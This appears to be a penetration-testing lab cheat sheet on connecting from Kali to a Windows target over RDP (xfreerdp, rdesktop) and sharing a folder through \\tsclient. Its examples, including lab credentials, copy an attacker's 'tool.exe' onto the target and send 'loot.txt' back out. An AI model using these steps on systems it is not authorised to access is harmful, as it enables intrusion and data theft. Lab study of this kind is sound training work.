## Remote Desktop Protocol (RDP) Connection & File Transfer (Kali to Windows)

### Quick Placeholder Guide
* `<TARGET_IP>`: The target Windows machine's IP address (e.g., `10.129.201.55`).
* `<USERNAME>`: Valid Windows username (e.g., `htb-student`).
* `<PASSWORD>`: Valid Windows password kept inside single quotes `' '` so special characters (like `!` or `@`) do not break the command.
* `<SHARE_NAME>`: Any name you want to give your shared folder in Windows (e.g., `KaliShare`).
* `<LOCAL_PATH>`: Full path of the Kali folder you want to share (e.g., `/home/kali/Pictures`).
* `<FILE_NAME>`: Name of the file you want to download to Windows (e.g., `tool.exe`).
* `<DEST_PATH>`: Destination folder path on the Windows target (e.g., `C:\Users\Public\`).
* `<TARGET_FILE>`: Full path of the file on the Windows target you want to upload back to Kali (e.g., `C:\Users\htb-student\Desktop\loot.txt`).

---

When we have GUI/RDP access to a Windows target, we can connect to its desktop and share a local Kali folder as a network drive (`\\tsclient\<SHARE_NAME>`). This lets us easily move files back and forth without starting an HTTP or SMB server.

### 1. Basic RDP Connection (`xfreerdp`)
**How to Use:** Run this command in your Kali terminal to open the remote Windows desktop, ignore SSL certificate warnings, keep your Kali keyboard shortcuts working (`-grab-keyboard`), and auto-adjust the screen size.

```bash
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>' /cert:ignore -grab-keyboard /dynamic-resolution
```

### 2. RDP Connection with Shared Kali Folder (`xfreerdp`)
**How to Use:** Add `/drive` to share your Kali folder inside the Windows machine (`\\tsclient\<SHARE_NAME>`) so you can copy and paste files easily.

```bash
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>' /drive:<SHARE_NAME>,<LOCAL_PATH> /cert:ignore -grab-keyboard /dynamic-resolution
```

**Lab Example:**
```bash
xfreerdp /v:10.129.201.55 /u:htb-student /p:'HTB_@cademy_stdnt!' /drive:KaliShare,/home/kali/Pictures /cert:ignore -grab-keyboard /dynamic-resolution
```

### 3. Alternative Tool (`rdesktop`)
**How to Use:** Use `rdesktop` if `xfreerdp` is not working or not installed.

```bash
rdesktop -u <USERNAME> -p '<PASSWORD>' -r disk:<SHARE_NAME>=<LOCAL_PATH> <TARGET_IP>
```

**Example:**
```bash
rdesktop -u htb-student -p 'HTB_@cademy_stdnt!' -r disk:KaliShare=/home/kali/Pictures 10.129.201.55
```

### 4. How to Access Your Shared Folder on Windows
* **Using File Explorer (GUI):** Open **This PC** and look under **Redirected drives and folders** for `<SHARE_NAME> on <HOSTNAME>`.
* **Using Command Prompt / PowerShell (CLI):** Copy files directly using the network path:

  ```cmd
  dir \\tsclient\<SHARE_NAME>
  copy \\tsclient\<SHARE_NAME>\<FILE_NAME> <DEST_PATH>
  copy <TARGET_FILE> \\tsclient\<SHARE_NAME>\
  ```

  **Example:**
  ```cmd
  dir \\tsclient\KaliShare
  copy \\tsclient\KaliShare\tool.exe C:\Users\Public\
  copy C:\Users\htb-student\Desktop\loot.txt \\tsclient\KaliShare\
  ```

> **Note:** On newer Kali Linux versions (like Kali 2026.2), if `xfreerdp` gives a syntax error, simply use `xfreerdp3` instead with the exact same options.
